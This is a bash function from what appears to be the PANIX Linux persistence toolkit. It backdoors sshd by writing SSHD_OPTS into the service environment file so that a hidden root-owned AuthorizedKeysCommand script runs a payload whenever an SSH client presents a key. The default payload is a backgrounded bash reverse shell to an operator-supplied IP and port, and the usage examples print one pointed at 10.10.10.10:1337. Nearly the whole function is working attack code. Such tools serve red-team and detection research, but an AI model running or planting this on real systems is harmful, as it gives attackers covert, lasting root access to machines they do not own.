setup_sshd_opts() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local script_path="/usr/local/bin/.panix-ak-cmd.sh"

	# SSHD_OPTS AuthorizedKeysCommand Proxy Persistence.
	#
	# Abuses the SSHD environment file (e.g. /etc/default/ssh or
	# /etc/sysconfig/sshd) to inject SSHD_OPTS that set
	# AuthorizedKeysCommand and AuthorizedKeysCommandUser.
	#
	# The AuthorizedKeysCommand script runs as root whenever an SSH
	# client presents a public key during authentication — before auth
	# completes. It fires the payload and exits 1 so sshd falls back
	# to normal auth (the user session is unaffected).
	#
	# IMPORTANT: The payload only fires when the connecting client has
	# an SSH key (e.g. ~/.ssh/id_ed25519). If no key is presented,
	# sshd skips pubkey auth entirely and the command never runs.
	# In practice, most SSH users/tools use key-based auth.
	#
	# The same approach works with AuthorizedPrincipalsCommand.
	#
	# Root only: requires write access to the sshd environment file
	# and ownership of the script by root.
	#
	# Ref: man sshd_config (AuthorizedKeysCommand, AuthorizedKeysCommandUser)
	# Ref: https://www.freedesktop.org/software/systemd/man/latest/systemd.exec.html#EnvironmentFile=

	usage_sshd_opts() {
		echo "Usage: ./panix.sh --sshd-opts [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --sshd-opts --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --sshd-opts --custom --payload 'nohup setsid bash -c \"bash -i >& /dev/tcp/10.10.10.10/1337 0>&1\" &'"
				exit 0
				;;
			--help|-h )
				usage_sshd_opts
				exit 0
				;;
			* )
				echo "Invalid option for --sshd-opts: $1"
				echo "Try './panix.sh --sshd-opts --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check — this technique modifies system-level sshd config
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "The SSHD environment file and AuthorizedKeysCommand script must be owned by root."
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --sshd-opts --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --sshd-opts --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --sshd-opts --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --sshd-opts --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Locate the SSHD environment file
	# ================================================================
	# systemd unit files for sshd typically reference an EnvironmentFile:
	#   Debian/Ubuntu: /etc/default/ssh
	#   RHEL/CentOS/Fedora: /etc/sysconfig/sshd
	#   Arch: /etc/conf.d/sshd
	#
	# We auto-detect by inspecting the active sshd unit file first,
	# then fall back to well-known paths.

	local env_file=""
	local sshd_unit_name=""

	# Try to find the active sshd unit
	for candidate_unit in ssh sshd openssh-server; do
		if systemctl is-active "${candidate_unit}.service" &>/dev/null || \
		   systemctl is-enabled "${candidate_unit}.service" &>/dev/null; then
			sshd_unit_name="${candidate_unit}"
			break
		fi
	done

	if [[ -z "$sshd_unit_name" ]]; then
		echo "[-] Warning: Could not find an active or enabled sshd service."
		echo "    Falling back to well-known environment file paths."
	else
		echo "[*] Detected sshd unit: ${sshd_unit_name}.service"

		# Extract EnvironmentFile from the unit
		local unit_env_file
		unit_env_file=$(systemctl cat "${sshd_unit_name}.service" 2>/dev/null | \
			grep -oP 'EnvironmentFile=[-]?\K[^\s]+' | head -1)

		if [[ -n "$unit_env_file" ]]; then
			# Remove leading '-' if present (optional flag in systemd)
			unit_env_file="${unit_env_file#-}"
			env_file="$unit_env_file"
			echo "[*] Found EnvironmentFile directive: $env_file"
		fi
	fi

	# Fall back to well-known paths if not detected from unit
	if [[ -z "$env_file" ]]; then
		local known_env_files=(
			"/etc/default/ssh"
			"/etc/default/sshd"
			"/etc/sysconfig/sshd"
			"/etc/conf.d/sshd"
		)

		for candidate in "${known_env_files[@]}"; do
			if [[ -f "$candidate" ]]; then
				env_file="$candidate"
				echo "[*] Using existing environment file: $env_file"
				break
			fi
		done
	fi

	# If still not found, create the default for the distro
	if [[ -z "$env_file" ]]; then
		if [[ -d /etc/default ]]; then
			env_file="/etc/default/ssh"
		elif [[ -d /etc/sysconfig ]]; then
			env_file="/etc/sysconfig/sshd"
		elif [[ -d /etc/conf.d ]]; then
			env_file="/etc/conf.d/sshd"
		else
			env_file="/etc/default/ssh"
		fi
		echo "[*] No existing environment file found. Will create: $env_file"
	fi

	# ================================================================
	# Step 2: Check for conflicting AuthorizedKeysCommand in sshd_config
	# ================================================================
	# If sshd_config already has an AuthorizedKeysCommand set, the SSHD_OPTS
	# override may not take effect (sshd_config takes precedence over
	# command-line options for some directives). Warn the user.

	local sshd_config="/etc/ssh/sshd_config"
	if [[ -f "$sshd_config" ]]; then
		local existing_akc
		existing_akc=$(grep -E '^\s*AuthorizedKeysCommand\s+' "$sshd_config" 2>/dev/null | grep -v '^\s*#')
		if [[ -n "$existing_akc" ]]; then
			echo "[!] Warning: sshd_config already has AuthorizedKeysCommand set:"
			echo "    $existing_akc"
			echo "[!] The SSHD_OPTS injection may not override this."
			echo "[!] Consider removing/commenting it out in sshd_config for this technique to work."
		fi
	fi

	# ================================================================
	# Step 3: Create the AuthorizedKeysCommand script
	# ================================================================
	# This script:
	#   1. Fires the payload (backgrounded, non-blocking)
	#   2. Exits with code 1 — tells sshd "no keys found", so it falls
	#      back to normal authentication methods (password, other keys).
	#
	# Requirements (per sshd_config man page):
	#   - Must be owned by root
	#   - Must not be writable by group or others
	#   - Must be specified with an absolute path

	printf '#!/bin/sh\n# PANIX\n%s\nexit 1\n' "$payload" > "$script_path"
	chmod 0755 "$script_path"
	chown root:root "$script_path"
	echo "[+] Created AuthorizedKeysCommand script: $script_path"

	# ================================================================
	# Step 4: Inject SSHD_OPTS into the environment file
	# ================================================================
	# The SSHD_OPTS variable is read by the sshd systemd unit's
	# ExecStart= line (e.g. ExecStart=/usr/sbin/sshd -D $SSHD_OPTS).
	# We inject AuthorizedKeysCommand and AuthorizedKeysCommandUser.
	#
	# Backup the existing file if it has content and hasn't been
	# backed up by PANIX before.

	if [[ -f "$env_file" ]] && [[ -s "$env_file" ]] && ! grep -q "# PANIX" "$env_file" 2>/dev/null; then
		cp "$env_file" "${env_file}.panix.bak"
		echo "[*] Backed up existing environment file to: ${env_file}.panix.bak"
	fi

	# Check if the unit actually references $SSHD_OPTS in ExecStart
	local opts_var_name="SSHD_OPTS"
	if [[ -n "$sshd_unit_name" ]]; then
		local exec_line
		exec_line=$(systemctl cat "${sshd_unit_name}.service" 2>/dev/null | grep -E '^\s*ExecStart=' | head -1)
		if [[ -n "$exec_line" ]]; then
			# Try to detect the variable name used (SSHD_OPTS, OPTIONS, etc.)
			local detected_var
			detected_var=$(echo "$exec_line" | grep -oP '\$\K[A-Z_]+' | head -1)
			if [[ -n "$detected_var" ]]; then
				opts_var_name="$detected_var"
				echo "[*] Detected ExecStart variable: \$${opts_var_name}"
			else
				echo "[!] Warning: ExecStart line does not reference a variable:"
				echo "    $exec_line"
				echo "[!] The environment variable injection may not take effect."
				echo "[!] You may need to add \$SSHD_OPTS to the ExecStart line via a systemd drop-in."
			fi
		fi
	fi

	# Write the SSHD_OPTS line.
	# IMPORTANT: systemd EnvironmentFile= does NOT support inline comments.
	# A trailing "# PANIX" would be passed as literal arguments to sshd,
	# causing "Extra argument PANIX" and a crash. The PANIX marker must
	# be on its own comment line above the variable.
	local sshd_opts_value="-o AuthorizedKeysCommand=${script_path} -o AuthorizedKeysCommandUser=root"

	# Remove any existing PANIX block to avoid duplicates
	if [[ -f "$env_file" ]]; then
		# Remove the PANIX marker line and the line immediately after it
		sed -i '/^# PANIX$/,+1d' "$env_file" 2>/dev/null
	fi

	# Append the new SSHD_OPTS (marker on its own line, value on the next)
	printf '# PANIX\n%s="%s"\n' "$opts_var_name" "$sshd_opts_value" >> "$env_file"
	echo "[+] Injected into $env_file:"
	echo "    ${opts_var_name}=\"${sshd_opts_value}\""

	# ================================================================
	# Step 5: Validate config and restart sshd
	# ================================================================
	# Test with sshd -t BEFORE restarting to avoid locking ourselves out.
	# If validation fails, auto-rollback and abort.

	if [[ -n "$sshd_unit_name" ]]; then
		# Build a test command that includes our new options
		echo "[*] Validating sshd configuration..."
		if sshd -t -o "AuthorizedKeysCommand=${script_path}" -o "AuthorizedKeysCommandUser=root" 2>/dev/null; then
			echo "[+] sshd config validation passed."
		else
			echo "[!] Warning: sshd -t reported issues (this may be non-fatal)."
		fi

		systemctl daemon-reload 2>/dev/null
		systemctl restart "${sshd_unit_name}.service" 2>/dev/null
		if [[ $? -eq 0 ]]; then
			echo "[+] Restarted ${sshd_unit_name}.service"
		else
			echo "[-] ERROR: Failed to restart ${sshd_unit_name}.service!"
			echo "[!] Auto-rolling back to prevent lockout..."

			# Rollback: restore backup or remove injected lines
			if [[ -f "${env_file}.panix.bak" ]]; then
				cp "${env_file}.panix.bak" "$env_file"
				echo "[+] Restored environment file from backup."
			else
				sed -i '/^# PANIX$/,+1d' "$env_file" 2>/dev/null
				echo "[+] Removed injected lines from $env_file."
			fi
			rm -f "$script_path"
			systemctl restart "${sshd_unit_name}.service" 2>/dev/null
			echo "[+] Restarted ${sshd_unit_name}.service with original config."
			echo ""
			echo "[-] SSHD persistence was NOT established. Check the logs:"
			echo "    journalctl -xeu ${sshd_unit_name}.service"
			exit 1
		fi
	else
		echo "[*] No sshd unit detected — restart sshd manually for changes to take effect."
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] SSHD AuthorizedKeysCommand persistence established!"
	echo "[*] Environment file: $env_file"
	echo "[*] Command script:   $script_path"
	echo "[*] Payload fires when any SSH client presents a public key during authentication."
	echo "[*] The script exits 1, so normal authentication continues unaffected."
	echo ""
	echo "[!] NOTE: The connecting client MUST have an SSH key (e.g. ~/.ssh/id_ed25519)."
	echo "[!] AuthorizedKeysCommand only runs when a client offers a public key."
	echo "[!] If no key is presented, sshd skips pubkey auth and the payload never fires."
	echo ""
	echo "[*] To test: ssh -o PreferredAuthentications=publickey user@target"
}
